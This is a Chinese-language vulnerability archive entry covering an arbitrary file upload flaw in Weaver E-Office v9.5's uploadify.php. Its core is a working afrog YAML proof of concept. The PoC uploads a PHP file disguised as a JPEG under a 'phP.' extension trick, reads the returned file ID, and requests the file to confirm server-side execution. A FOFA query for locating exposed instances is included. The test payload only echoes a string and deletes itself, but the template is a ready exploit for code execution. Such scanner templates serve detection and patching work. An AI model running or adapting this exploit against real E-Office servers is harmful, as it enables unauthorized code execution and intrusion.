---
title: 'eoffice-v9-uploadify-fileupload: 泛微 E-Office v9.5 uploadify 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微E Office v9.5
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eoffice-v9-uploadify-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/ygi1DX8D6VSdk9fXPnCEydKShejBWlO8I6Q1SfS5nqBpg7Um346c_l9qwtIAF1AibXKv4RiP9wagiNPvRs8JkmGKApBM6LXnp2wBeyHaDwp2CQxEcWyvt6-Z6n0s3rpCjqxZdEo
references:
- https://blog.csdn.net/qq_34780861/article/details/138106085
- https://xxzx.aku.edu.cn/info/1222/2054.htm
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AE
- https://download.sangfor.com.cn/a88354b04cff4ea09df46f60dae4592f.pdf
- https://www.cnblogs.com/KHZ521/p/15665903.html
- https://developer.aliyun.com/article/1564877
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AEe-office-uploadify.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1952621.html
- https://www.ctfiot.com/13682.html
- https://blog.csdn.net/qq_41904294/article/details/130832416
---

# eoffice-v9-uploadify-fileupload: 泛微 E-Office v9.5 uploadify 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ygi1DX8D6VSdk9fXPnCEydKShejBWlO8I6Q1SfS5nqBpg7Um346c_l9qwtIAF1AibXKv4RiP9wagiNPvRs8JkmGKApBM6LXnp2wBeyHaDwp2CQxEcWyvt6-Z6n0s3rpCjqxZdEo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微E Office v9.5
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

weaver E-Office v9.5 file upload vulnerability official website:https://www.e-office.cn/fofa: app="泛微-EOffice"

## PoC

```yaml
id: eoffice-v9-uploadify-fileupload

info:
  name: 泛微 E-Office v9.5 uploadify 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    weaver E-Office v9.5 file upload vulnerability official website:https://www.e-office.cn/
    fofa: app="泛微-EOffice"
  reference:
    - https://github.com/sunyixuan1228/cve/blob/main/weaver.md?ref=www.ctfiot.com
    - https://www.ctfiot.com/116750.html
  tags: eoffice,ecology,fileupload
  created: 2023/07/11

set:
  randstr: randomLowercase(4)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /inc/jquery/uploadify/uploadify.php
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"Filedata\";filename=\"uploadsavex.phP.\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        <?php echo \"{{randbody}}\";unlink(__FILE__);?>\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: 'response.status == 200 && "[0-9]{10}".bmatches(response.body)'
    output:
      search: '"(?P<filename>[0-9]{10})".bsubmatch(response.body)'
      filename: search["filename"]
  r1:
    request:
      method: GET
      path: /attachment/{{filename}}/uploadsavex.phP
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_eoffice-v9-uploadify-fileupload-泛微-e-office-v9-5-uploadify-任意文件上传漏洞.yaml`](../../pocs/2025/2025_eoffice-v9-uploadify-fileupload-泛微-e-office-v9-5-uploadify-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eoffice-v9-uploadify-fileupload.yaml
- https://blog.csdn.net/qq_34780861/article/details/138106085
- https://xxzx.aku.edu.cn/info/1222/2054.htm
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AE
- https://download.sangfor.com.cn/a88354b04cff4ea09df46f60dae4592f.pdf
- https://www.cnblogs.com/KHZ521/p/15665903.html
- https://developer.aliyun.com/article/1564877
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AEe-office-uploadify.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1952621.html
- https://www.ctfiot.com/13682.html
- https://blog.csdn.net/qq_41904294/article/details/130832416
